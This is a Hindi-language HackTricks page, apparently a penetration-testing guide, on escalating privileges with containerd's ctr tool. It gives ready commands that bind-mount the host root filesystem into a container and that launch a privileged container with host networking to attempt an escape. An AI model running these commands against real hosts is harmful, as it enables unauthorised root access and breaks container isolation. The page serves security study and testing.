# <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Containerd (ctr) विशेषाधिकार उन्नयन

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>बुनियादी जानकारी

यह जानने के लिए कि कंटेनर स्टैक में **`containerd` और `ctr` की जगह कहाँ है**, इस लिंक पर जाएँ:

{{#ref}}
container-security/runtimes-and-engines.md
{{#endref}}

## PE 1

यदि आपको पता चलता है कि होस्ट पर `ctr` कमांड मौजूद है, जो containerd के साथ शामिल मूल CLI है:<sup>[[1]](#references)</sup>

```bash
which ctr
/usr/bin/ctr
```

आप containerd को ज्ञात इमेज की सूची देख सकते हैं:<sup>[[2]](#references)</sup>

```bash
ctr image list
REF                                  TYPE                                                 DIGEST                                                                  SIZE      PLATFORMS   LABELS
registry:5000/alpine:latest application/vnd.docker.distribution.manifest.v2+json sha256:0565dfc4f13e1df6a2ba35e8ad549b7cb8ce6bccbc472ba69e3fe9326f186fe2 100.1 MiB linux/amd64 -
registry:5000/ubuntu:latest application/vnd.docker.distribution.manifest.v2+json sha256:ea80198bccd78360e4a36eb43f386134b837455dc5ad03236d97133f3ed3571a 302.8 MiB linux/amd64 -
```

फिर **उनमें से किसी एक इमेज को चलाएँ और होस्ट के रूट को कंटेनर के रूट पर पुनरावर्ती रूप से बाइंड-माउंट करें**:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
ctr run --mount type=bind,src=/,dst=/,options=rbind -t registry:5000/ubuntu:latest ubuntu bash
```

## PE 2

कंटेनर को विशेषाधिकार प्राप्त मोड में चलाएँ और एस्केप की जाँच करें।\
आप होस्ट नेटवर्किंग का उपयोग करके विशेषाधिकार प्राप्त कंटेनर इस तरह चला सकते हैं:<sup>[[5]](#references)[[6]](#references)</sup>

```bash
 ctr run --privileged --net-host -t registry:5000/modified-ubuntu:latest ubuntu bash
```

`--privileged` प्रक्रिया को कॉलर की प्रभावी Linux क्षमताएँ देता है और कई आइसोलेशन नियंत्रण हटा देता है, लेकिन एस्केप होना परिवेश पर निर्भर रहता है; इसके लिए जाँच करने हेतु अगले पृष्ठ पर बताए गए तरीकों का उपयोग करें:<sup>[[5]](#references)</sup>

{{#ref}}
container-security/
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [containerd के साथ शुरुआत करना](https://github.com/containerd/containerd/blob/main/docs/getting-started.md)
- [2] [ctr image कमांड का कार्यान्वयन](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/images/images.go)
- [3] [ctr run कमांड का कार्यान्वयन](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/run/run.go)
- [4] [Linux kernel shared-subtree दस्तावेज़](https://docs.kernel.org/filesystems/sharedsubtree.html)
- [5] [containerd OCI पैकेज: `WithPrivileged`](https://pkg.go.dev/github.com/containerd/containerd%40v1.7.33/oci)
- [6] [containerd `ctr` कमांड फ़्लैग](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/commands.go)

{{#include ../../banners/hacktricks-training.md}}
